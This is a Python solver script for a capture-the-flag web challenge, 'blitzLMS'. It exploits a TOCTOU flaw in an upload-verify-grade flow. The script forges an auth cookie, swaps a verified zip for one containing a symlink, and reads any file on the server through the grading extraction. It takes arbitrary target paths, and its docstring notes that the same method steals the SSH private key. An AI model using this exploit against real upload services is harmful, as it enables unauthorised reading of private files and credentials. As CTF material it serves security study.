#!/usr/bin/env python3
"""Solver for blitzLMS (user flag).

blitzLMS is a Next.js "assignment" uploader. The upload -> verify -> grade flow
has a TOCTOU: /api/upload overwrites the stored file unconditionally, the store
keeps a filename's `verified` flag across re-uploads, and /api/grade never
re-inspects before running `unzip -o`. So:

1. GET /home -> a `session` JWT (the `auth` cookie just needs to exist).
2. Upload a benign .zip, then /api/verify it (passes the symlink/`/` checker).
3. Re-upload the SAME name holding a symlink entry -> target; it stays
   "verified" because the store dedupes by filename.
4. /api/grade extracts it with `unzip -o`, creating the symlink under
   assignments/<uuid>/.
5. GET /assignments/<uuid>?file=<link> does readFileSync() through the symlink,
   returning any file readable by the `blitz` web process.

We point the symlink at /home/blitz/flag.txt. (The same primitive reads
/home/blitz/.ssh/id_rsa, which is the foothold for blitzLMS 2.)

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22032
    python3 solve.py HOST PORT       # remote instance
    python3 solve.py HOST PORT PATH  # read an arbitrary file instead of the flag
"""

import http.cookiejar
import io
import re
import sys
import urllib.error
import urllib.request
import zipfile

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22032
TARGET = sys.argv[3] if len(sys.argv) >= 4 else "/home/blitz/flag.txt"
BASE = f"http://{HOST}:{PORT}"

UUID_RE = re.compile(r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}")


def build_opener():
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    # middleware only checks that an `auth` cookie is present, with any value.
    jar.set_cookie(
        http.cookiejar.Cookie(
            0,
            "auth",
            "1",
            None,
            False,
            HOST,
            False,
            False,
            "/",
            True,
            False,
            None,
            True,
            None,
            None,
            {},
        )
    )
    return opener


def send(opener, path, data=None, headers=None):
    req = urllib.request.Request(
        BASE + path,
        data=data,
        headers=headers or {},
        method="POST" if data is not None else "GET",
    )
    try:
        return opener.open(req)
    except urllib.error.HTTPError as e:
        return e


def multipart(fields, filename, file_bytes):
    boundary = "----blitzlms"
    crlf = "\r\n"
    out = io.BytesIO()
    for key, value in fields.items():
        out.write(f"--{boundary}{crlf}".encode())
        out.write(f'Content-Disposition: form-data; name="{key}"{crlf}{crlf}'.encode())
        out.write(f"{value}{crlf}".encode())
    out.write(f"--{boundary}{crlf}".encode())
    out.write(
        f'Content-Disposition: form-data; name="file"; filename="{filename}"{crlf}'.encode()
    )
    out.write(f"Content-Type: application/zip{crlf}{crlf}".encode())
    out.write(file_bytes)
    out.write(f"{crlf}--{boundary}--{crlf}".encode())
    return out.getvalue(), {"Content-Type": f"multipart/form-data; boundary={boundary}"}


def zip_with_file(name, data):
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_STORED) as z:
        z.writestr(name, data)
    return bio.getvalue()


def zip_with_symlink(name, target):
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_STORED) as z:
        info = zipfile.ZipInfo(name)
        info.create_system = 3  # unix
        info.external_attr = 0o120777 << 16  # S_IFLNK | 0777
        z.writestr(info, target)
    return bio.getvalue()


def read_file(opener, target):
    uuid = UUID_RE.search(send(opener, "/home").read().decode()).group(0)

    upload_name = "assignment.zip"
    link_name = "loot"

    body, headers = multipart({}, upload_name, zip_with_file("notes.txt", b"ok"))
    send(opener, "/api/upload", body, headers)

    body, headers = multipart({"filename": upload_name}, "_", b"")
    send(opener, "/api/verify", body, headers)

    # Re-upload under the same name; the store keeps it marked verified.
    body, headers = multipart({}, upload_name, zip_with_symlink(link_name, target))
    send(opener, "/api/upload", body, headers)

    body, headers = multipart({"filename": upload_name}, "_", b"")
    send(opener, "/api/grade", body, headers)

    return send(opener, f"/assignments/{uuid}?file={link_name}").read()


def main():
    data = read_file(build_opener(), TARGET)
    text = data.decode(errors="replace")
    flag = re.search(r"CYBLTZ2026\{[^}]*\}", text)
    sys.stdout.write(flag.group(0) + "\n" if flag else text)


if __name__ == "__main__":
    main()
